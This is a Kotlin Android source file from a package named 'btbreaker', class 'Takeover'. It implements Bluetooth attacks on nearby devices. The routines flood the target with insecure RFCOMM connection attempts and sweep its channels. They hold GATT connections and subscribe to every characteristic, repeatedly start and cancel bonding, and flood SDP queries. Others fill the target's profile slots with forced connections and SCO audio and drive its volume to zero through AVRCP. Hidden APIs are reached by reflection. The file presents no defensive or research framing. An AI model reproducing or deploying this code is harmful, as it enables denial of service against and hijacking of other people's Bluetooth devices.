package com.venice.btbreaker

import android.annotation.SuppressLint
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothGatt
import android.bluetooth.BluetoothGattCallback
import android.bluetooth.BluetoothManager
import android.bluetooth.BluetoothProfile
import android.bluetooth.BluetoothSocket
import android.content.Context
import kotlinx.coroutines.CompletableDeferred
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.suspendCancellableCoroutine
import kotlinx.coroutines.withContext
import kotlinx.coroutines.withTimeoutOrNull
import java.util.UUID
import kotlin.coroutines.resume

class Takeover(private val ctx: Context) {

    companion object {
        val SPP: UUID = UUID.fromString("00001101-0000-1000-8000-00805F9B34FB")
        private const val MAX_HOLDS = 8
        private const val P_AVRCP = 17
        private const val TRANSPORT_LE = 2
        private const val TRANSPORT_BR = 1
        private const val BOND_BONDING = 11
    }

    private val holds = HashMap<String, BluetoothGatt>()
    private val adapter get() =
        (ctx.getSystemService(Context.BLUETOOTH_SERVICE) as BluetoothManager).adapter

    // ------------------------------------------------------------- helpers

    private fun refreshGatt(g: BluetoothGatt) =
        runCatching { BluetoothGatt::class.java.getMethod("refresh").invoke(g) }

    private fun connectLe(device: BluetoothDevice, cb: BluetoothGattCallback): BluetoothGatt? =
        runCatching {
            BluetoothDevice::class.java.getMethod(
                "connectGatt", Context::class.java, Boolean::class.javaPrimitiveType,
                BluetoothGattCallback::class.java, Int::class.javaPrimitiveType
            ).invoke(device, ctx, false, cb, TRANSPORT_LE) as BluetoothGatt
        }.getOrNull()

    private fun createBond(device: BluetoothDevice, transport: Int): Boolean = runCatching {
        BluetoothDevice::class.java
            .getMethod("createBond", Int::class.javaPrimitiveType)
            .invoke(device, transport) as Boolean
    }.getOrDefault(false)

    private fun profileConnect(proxy: BluetoothProfile, device: BluetoothDevice): Boolean = runCatching {
        proxy.javaClass.getMethod("connect", BluetoothDevice::class.java)
            .invoke(proxy, device) as? Boolean ?: false
    }.getOrDefault(false)

    private fun startSco(proxy: BluetoothProfile) = runCatching {
        proxy.javaClass.getMethod("startScoUsingVirtualVoiceCall").invoke(proxy)
    }

    private fun volumeZero(proxy: BluetoothProfile, device: BluetoothDevice) = runCatching {
        proxy.javaClass.getMethod(
            "setAbsoluteVolume", BluetoothDevice::class.java, Int::class.javaPrimitiveType
        ).invoke(proxy, device, 0)
    }

    private fun bondState(device: BluetoothDevice): Int =
        runCatching { BluetoothDevice::class.java.getMethod("getBondState").invoke(device) as Int }
            .getOrDefault(10)

    // ------------------------------------------------------------- page

    @SuppressLint("MissingPermission")
    suspend fun page(device: BluetoothDevice, worker: RadioWorker, priority: Int = RadioWorker.P_PREEMPT): LinkResult =
        worker.run(priority) {
            val socket = runCatching { device.createInsecureRfcommSocketToServiceRecord(SPP) }.getOrNull()
                ?: return@run LinkResult.Refused(-2)

            val job = withContext(Dispatchers.IO) {
                withTimeoutOrNull(2_400) { runCatching { socket.connect() } }
            }
            val result = when {
                job == null -> { runCatching { socket.close() }; LinkResult.Timeout }
                job.isSuccess -> LinkResult.Ok("rfcomm")
                else -> LinkProbe.classify(job.exceptionOrNull() ?: Throwable())
            }
            if (!result.isOk) runCatching { socket.close() }
            result
        }

    suspend fun pageStorm(device: BluetoothDevice, worker: RadioWorker, bursts: Int = 3): LinkResult {
        var last: LinkResult = LinkResult.Timeout
        for (i in 0 until bursts) {
            last = page(device, worker)
            if (last.isOk) return last
            if (i == 0) delay(60) else delay(140L * i)
        }
        return last
    }

    // ------------------------------------------------------------- rfcomm

    @SuppressLint("MissingPermission")
    suspend fun rfcommSweep(device: BluetoothDevice, worker: RadioWorker, channels: IntRange = 1..12): LinkResult {
        for (ch in channels) {
            val r = worker.run(RadioWorker.P_NORMAL) {
                val s = runCatching {
                    val m = device.javaClass.getMethod("createRfcommSocket", Int::class.javaPrimitiveType)
                    m.invoke(device, ch) as BluetoothSocket
                }.getOrNull() ?: return@run null

                val job = withContext(Dispatchers.IO) {
                    withTimeoutOrNull(1_800) { runCatching { s.connect() } }
                }
                if (job?.isSuccess == true) LinkResult.Ok("ch$ch")
                else { runCatching { s.close() }; null }
            }
            if (r != null) return r
        }
        return LinkResult.Timeout
    }

    // ------------------------------------------------------------- gatt

    @SuppressLint("MissingPermission")
    suspend fun gattProbe(device: BluetoothDevice, worker: RadioWorker, hold: Boolean = true): LinkResult {
        val gate = CompletableDeferred<LinkResult>()
        var gatt: BluetoothGatt? = null

        worker.run(RadioWorker.P_NORMAL) {
            val cb = object : BluetoothGattCallback() {
                override fun onConnectionStateChange(g: BluetoothGatt, status: Int, newState: Int) {
                    if (newState == BluetoothProfile.STATE_CONNECTED) {
                        refreshGatt(g)
                        runCatching { g.requestConnectionPriority(BluetoothGatt.CONNECTION_PRIORITY_HIGH) }
                        runCatching {
                            g.javaClass.getMethod(
                                "setPreferredPhy", Int::class.javaPrimitiveType,
                                Int::class.javaPrimitiveType, Int::class.javaPrimitiveType
                            ).invoke(g, TRANSPORT_LE, TRANSPORT_LE, 0)
                        }
                        runCatching { g.discoverServices() }
                    } else {
                        gate.complete(LinkProbe.classifyGatt(status))
                    }
                }

                override fun onServicesDiscovered(g: BluetoothGatt, status: Int) {
                    var chars = 0
                    g.services.forEach { svc -> svc.characteristics.forEach { c ->
                        chars++
                        runCatching { g.setCharacteristicNotification(c, true) }
                    } }
                    gate.complete(LinkResult.Ok("${g.services.size}svc/${chars}ch"))
                }
            }
            gatt = connectLe(device, cb)
        }

        val result = withTimeoutOrNull(5_000) { gate.await() } ?: LinkResult.Timeout
        val g = gatt

        if (result.isOk && hold && g != null) {
            if (holds.size >= MAX_HOLDS) holds.keys.firstOrNull()?.let { releaseHold(it) }
            holds[device.address]?.let { runCatching { it.close() } }
            holds[device.address] = g
        } else if (g != null) {
            worker.run(RadioWorker.P_IDLE) {
                runCatching { g.disconnect() }
                runCatching { g.close() }
            }
        }
        return result
    }

    fun releaseHold(mac: String) {
        holds.remove(mac)?.let { g ->
            runCatching { g.disconnect() }
            runCatching { g.close() }
        }
    }

    fun releaseAll() {
        holds.keys.toList().forEach { releaseHold(it) }
    }

    // ------------------------------------------------------------- bond

    @SuppressLint("MissingPermission")
    suspend fun bondChurn(device: BluetoothDevice, worker: RadioWorker, cycles: Int = 3): LinkResult {
        var reached = 0
        for (i in 0 until cycles) {
            val bonding = worker.run(RadioWorker.P_NORMAL) {
                val ok = createBond(device, if (i % 2 == 0) TRANSPORT_BR else TRANSPORT_LE)
                if (!ok) false else withTimeoutOrNull(3_000) {
                    while (bondState(device) != BOND_BONDING) delay(35)
                    true
                } == true
            }
            if (bonding) {
                reached++
                page(device, worker)
            }

            worker.run(RadioWorker.P_NORMAL) {
                runCatching {
                    BluetoothDevice::class.java.getMethod("cancelBondProcess").invoke(device)
                }
                if (i < cycles - 1) {
                    withTimeoutOrNull(1_000) {
                        while (bondState(device) == BOND_BONDING) delay(35)
                    }
                    runCatching { BluetoothDevice::class.java.getMethod("removeBond").invoke(device) }
                    delay(120)
                }
            }
        }
        return if (reached > 0) LinkResult.Ok("bonding x$reached") else LinkResult.Rejected
    }

    // ------------------------------------------------------------- sdp

    suspend fun sdpFlood(device: BluetoothDevice, worker: RadioWorker, bursts: Int = 5): LinkResult =
        worker.run(RadioWorker.P_NORMAL) {
            var n = 0
            repeat(bursts) {
                runCatching { device.fetchUuidsWithSdp() }
                n++
                delay(180)
            }
            LinkResult.Ok("sdp x$n")
        }

    // ------------------------------------------------------------- saturation

    @SuppressLint("MissingPermission")
    suspend fun saturate(device: BluetoothDevice, worker: RadioWorker, profiles: List<Int>): LinkResult {
        val opened = mutableListOf<Pair<Int, BluetoothProfile>>()
        var held = 0

        for (p in profiles) {
            val proxy = withTimeoutOrNull(3_000) { openProxy(p) } ?: continue
            opened += p to proxy

            val ok = profileConnect(proxy, device)
            if (ok) {
                held++
                if (p == BluetoothProfile.HEADSET) startSco(proxy)
            }
        }

        if (held > 0) delay(2_200)
        opened.forEach { (id, p) -> runCatching { adapter.closeProfileProxy(id, p) } }

        return if (held > 0) LinkResult.Ok("slots x$held") else LinkResult.Refused(-2)
    }

    private suspend fun openProxy(profile: Int): BluetoothProfile? = suspendCancellableCoroutine { cont ->
        val listener = object : BluetoothProfile.ServiceListener {
            override fun onServiceConnected(id: Int, p: BluetoothProfile) {
                if (cont.isActive) cont.resume(p)
            }
            override fun onServiceDisconnected(id: Int) {
                if (cont.isActive) cont.resume(null)
            }
        }
        if (!runCatching { adapter.getProfileProxy(ctx, listener, profile) }.getOrDefault(false)) {
            cont.resume(null)
        }
    }

    // ------------------------------------------------------------- avrcp

    @SuppressLint("MissingPermission")
    suspend fun avrcpHammer(device: BluetoothDevice): LinkResult {
        val proxy = withTimeoutOrNull(3_000) { openProxy(P_AVRCP) } ?: return LinkResult.Unsupported
        return try {
            repeat(3) {
                volumeZero(proxy, device)
                delay(220)
            }
            LinkResult.Ok("avrcp vol0")
        } finally {
            runCatching { adapter.closeProfileProxy(P_AVRCP, proxy) }
        }
    }
}
